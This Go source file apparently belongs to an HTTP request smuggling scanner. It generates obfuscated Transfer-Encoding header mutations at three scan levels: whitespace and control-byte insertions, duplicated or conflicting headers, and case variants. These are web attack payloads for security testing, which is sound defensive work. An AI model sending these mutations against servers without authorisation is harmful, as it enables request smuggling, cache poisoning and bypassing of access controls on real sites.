package payloads

import "fmt"

// Level selects how many Transfer-Encoding mutations a scan tries.
type Level string

const (
	LevelFast       Level = "fast"
	LevelDefault    Level = "default"
	LevelExhaustive Level = "exhaustive"
)

// Mutation is one Transfer-Encoding header line, possibly obfuscated.
type Mutation struct {
	Name   string
	Header string
	Plain  bool
}

// Mutations returns the header set for a scan level, plain header first.
func Mutations(level Level) []Mutation {
	out := []Mutation{
		{Name: "plain", Header: "Transfer-Encoding: chunked", Plain: true},
		{Name: "space-before-colon", Header: "Transfer-Encoding : chunked"},
		{Name: "tab-value", Header: "Transfer-Encoding:\tchunked"},
		{Name: "xchunked", Header: "Transfer-Encoding: xchunked"},
		{Name: "trailing-space", Header: "Transfer-Encoding: chunked "},
		{Name: "double-chunked", Header: "Transfer-Encoding: chunked\r\nTransfer-Encoding: chunked"},
	}
	if level == LevelFast {
		return out
	}

	out = append(out,
		Mutation{Name: "leading-space", Header: " Transfer-Encoding: chunked"},
		Mutation{Name: "tab-name", Header: "Transfer-Encoding\t:\tchunked"},
		Mutation{Name: "trailing-tab", Header: "Transfer-Encoding: chunked\t"},
		Mutation{Name: "chunked-identity", Header: "Transfer-Encoding: chunked\r\nTransfer-Encoding: identity"},
		Mutation{Name: "identity-chunked", Header: "Transfer-Encoding: identity\r\nTransfer-Encoding: chunked"},
		Mutation{Name: "chunked-cow", Header: "Transfer-Encoding: chunked\r\nTransfer-Encoding: cow"},
		Mutation{Name: "cow-chunked", Header: "Transfer-Encoding: cow\r\nTransfer-Encoding: chunked"},
		Mutation{Name: "comma-cow", Header: "Transfer-Encoding: chunked, cow"},
		Mutation{Name: "comma-chunked", Header: "Transfer-Encoding: cow, chunked"},
		Mutation{Name: "quoted", Header: "Transfer-Encoding: \"chunked\""},
		Mutation{Name: "aposed", Header: "Transfer-Encoding: 'chunked'"},
		Mutation{Name: "lazy", Header: "Transfer-Encoding: chunk"},
		Mutation{Name: "mixed-case", Header: "TrAnSFer-EnCODinG: cHuNkeD"},
		Mutation{Name: "upper", Header: "TRANSFER-ENCODING: CHUNKED"},
		Mutation{Name: "join-space", Header: "Transfer Encoding: chunked"},
		Mutation{Name: "join-underscore", Header: "Transfer_Encoding: chunked"},
		Mutation{Name: "cr-trailing", Header: "Transfer-Encoding: chunked\r"},
		Mutation{Name: "xprefix-cr", Header: "X: X\rTransfer-Encoding: chunked"},
		Mutation{Name: "xprefix-lf", Header: "X: X\nTransfer-Encoding: chunked"},
		Mutation{Name: "midspace-0b", Header: "Transfer-Encoding:\x0bchunked"},
		Mutation{Name: "midspace-0c", Header: "Transfer-Encoding:\x0cchunked"},
		Mutation{Name: "midspace-1f", Header: "Transfer-Encoding:\x1fchunked"},
		Mutation{Name: "midspace-7f", Header: "Transfer-Encoding:\x7fchunked"},
		Mutation{Name: "midspace-a0", Header: "Transfer-Encoding:\xa0chunked"},
		Mutation{Name: "midspace-ff", Header: "Transfer-Encoding:\xffchunked"},
		Mutation{Name: "prespace-0b", Header: "\x0bTransfer-Encoding: chunked"},
		Mutation{Name: "postspace-0b", Header: "Transfer-Encoding\x0b: chunked"},
		Mutation{Name: "endspace-0b", Header: "Transfer-Encoding: chunked\x0b"},
		Mutation{Name: "xprespace-0b", Header: "X: X\x0bTransfer-Encoding: chunked"},
		Mutation{Name: "endspacex-0b", Header: "Transfer-Encoding: chunked\x0bX: X"},
	)
	if level == LevelDefault {
		return out
	}

	// Exhaustive adds every control byte and every high byte in the four positions.
	seen := make(map[string]bool, len(out))
	for _, m := range out {
		seen[m.Name] = true
	}
	add := func(m Mutation) {
		if seen[m.Name] {
			return
		}
		seen[m.Name] = true
		out = append(out, m)
	}
	for _, i := range controlBytes() {
		c := string([]byte{byte(i)})
		tag := fmt.Sprintf("%02x", i)
		add(Mutation{Name: "midspace-" + tag, Header: "Transfer-Encoding:" + c + "chunked"})
		add(Mutation{Name: "postspace-" + tag, Header: "Transfer-Encoding" + c + ": chunked"})
		add(Mutation{Name: "prespace-" + tag, Header: c + "Transfer-Encoding: chunked"})
		add(Mutation{Name: "endspace-" + tag, Header: "Transfer-Encoding: chunked" + c})
		add(Mutation{Name: "xprespace-" + tag, Header: "X: X" + c + "Transfer-Encoding: chunked"})
		add(Mutation{Name: "endspacex-" + tag, Header: "Transfer-Encoding: chunked" + c + "X: X"})
	}
	return out
}

// controlBytes returns the non-printable bytes worth trying in a header.
func controlBytes() []int {
	var out []int
	for i := 0x01; i <= 0x1f; i++ {
		out = append(out, i)
	}
	for i := 0x7f; i <= 0xff; i++ {
		out = append(out, i)
	}
	return out
}
